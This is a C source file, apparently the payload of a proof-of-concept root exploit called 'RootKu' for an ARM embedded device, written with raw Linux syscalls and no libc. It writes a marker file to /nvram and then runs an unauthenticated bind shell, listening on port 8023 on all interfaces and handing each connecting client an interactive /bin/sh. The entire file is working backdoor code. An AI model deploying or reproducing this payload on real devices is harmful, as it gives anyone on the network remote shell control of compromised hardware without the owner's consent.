/* Freestanding ARM static shell server for the RootKu boot payload.
 * Listens on 0.0.0.0:8023, forks a /bin/sh per connection.
 * No libc: raw EABI syscalls only.
 */
typedef unsigned int u32;
typedef unsigned short u16;

static long sc(long n, long a1, long a2, long a3, long a4, long a5, long a6)
{
    register long r7 __asm__("r7") = n;
    register long r0 __asm__("r0") = a1;
    register long r1 __asm__("r1") = a2;
    register long r2 __asm__("r2") = a3;
    register long r3 __asm__("r3") = a4;
    register long r4 __asm__("r4") = a5;
    register long r5 __asm__("r5") = a6;
    __asm__ volatile("svc 0"
                     : "+r"(r0)
                     : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7)
                     : "memory");
    return r0;
}

struct sockaddr_in {
    u16 sin_family;
    u16 sin_port;
    u32 sin_addr;
    char zero[8];
};

static void marker(const char *path, const char *msg)
{
    long fd = sc(5, (long)path, 01 | 0100 | 01000, 0644, 0, 0, 0); /* open O_WRONLY|O_CREAT|O_TRUNC */
    if (fd < 0) return;
    long n = 0;
    while (msg[n]) n++;
    sc(4, fd, (long)msg, n, 0, 0, 0);
    sc(6, fd, 0, 0, 0, 0, 0);
}

void _start(void)
{
    marker("/nvram/RootKu_POC", "root\n");

    long s = sc(281, 2 /*AF_INET*/, 1 /*SOCK_STREAM*/, 0, 0, 0, 0);
    if (s < 0) sc(1, 1, 0, 0, 0, 0, 0);

    struct sockaddr_in a;
    a.sin_family = 2;
    a.sin_port = (u16)((8023 >> 8) | ((8023 & 0xff) << 8));
    a.sin_addr = 0;
    int i;
    for (i = 0; i < 8; i++) a.zero[i] = 0;

    if (sc(282, s, (long)&a, 16, 0, 0, 0) < 0) sc(1, 2, 0, 0, 0, 0, 0);
    if (sc(284, s, 4, 0, 0, 0, 0) < 0) sc(1, 3, 0, 0, 0, 0, 0);

    for (;;) {
        long c = sc(285, s, 0, 0, 0, 0, 0);
        if (c < 0) continue;
        long p = sc(2, 0, 0, 0, 0, 0, 0); /* fork */
        if (p == 0) {
            sc(63, c, 0, 0, 0, 0, 0);
            sc(63, c, 1, 0, 0, 0, 0);
            sc(63, c, 2, 0, 0, 0, 0);
            char *argv[3];
            argv[0] = (char *)"/bin/sh";
            argv[1] = (char *)"-i";
            argv[2] = 0;
            char *envp[1];
            envp[0] = 0;
            sc(11, (long)argv[0], (long)argv, (long)envp, 0, 0, 0);
            sc(1, 127, 0, 0, 0, 0, 0);
        } else {
            sc(6, c, 0, 0, 0, 0, 0);
            sc(114, -1, 0, 1 /*WNOHANG*/, 0, 0, 0); /* reap zombies */
        }
    }
}
